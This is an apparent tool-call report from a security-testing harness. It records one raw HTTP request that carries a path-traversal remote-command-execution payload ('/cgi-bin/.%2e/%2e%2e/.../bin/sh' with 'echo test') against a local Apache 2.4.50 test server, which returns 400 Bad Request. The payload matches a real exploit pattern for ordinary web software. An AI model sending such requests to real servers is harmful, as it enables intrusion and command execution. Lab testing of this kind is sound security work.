# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-1
- **Identifier**: cgi_single_encoding_rce_test
- **Call ID**: 3IfQ6gPNilcpk0U7r2hX7Dkoj0H

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: "no"
keyword: test
method: GET
packet: |-
    GET /cgi-bin/.%2e/%2e%2e/%2e%2e/%2e%2e/bin/sh HTTP/1.1
    Host: 127.0.0.1:32796
    User-Agent: Mozilla/5.0
    Accept: */*
    Content-Type: application/x-www-form-urlencoded

    echo test
redirect-times: 0
show-request: "yes"
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: Packet (raw HTTP request)
[info] packet target: [GET] http://127.0.0.1:32796/cgi-bin/.%2e/%2e%2e/%2e%2e/%2e%2e/bin/sh (https=false)
[info] request packet (196 bytes):
GET /cgi-bin/.%2e/%2e%2e/%2e%2e/%2e%2e/bin/sh HTTP/1.1
Host: 127.0.0.1:32796
User-Agent: Mozilla/5.0
Accept: */*
Content-Type: application/x-www-form-urlencoded
Content-Length: 9

echo test
[info] remote 127.0.0.1:32796 is open
[info] dns: 350ns, connect: 427.955µs, server: 881.572µs, total: 1.860624ms
[info] response: HTTP/1.1 400 Bad Request (body size: 226)
[info] request packet [size:196] saved to /home/djx/yakit-projects/temp/http-request-2028581817.txt
[info] response packet [size:406] saved to /home/djx/yakit-projects/temp/http-response-3982176051.txt
[info] response packet (406 bytes):
HTTP/1.1 400 Bad Request
Date: Thu, 03 Dec 2026 05:09:30 GMT
Server: Apache/2.4.50 (Unix)
Connection: close
Content-Type: text/html; charset=iso-8859-1
Content-Length: 226

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>400 Bad Request</title>
</head><body>
<h1>Bad Request</h1>
<p>Your browser sent a request that this server could not understand.<br />
</p>
</body></html>

[info] searching keyword pattern: test
``````````

## STDERR

(empty)
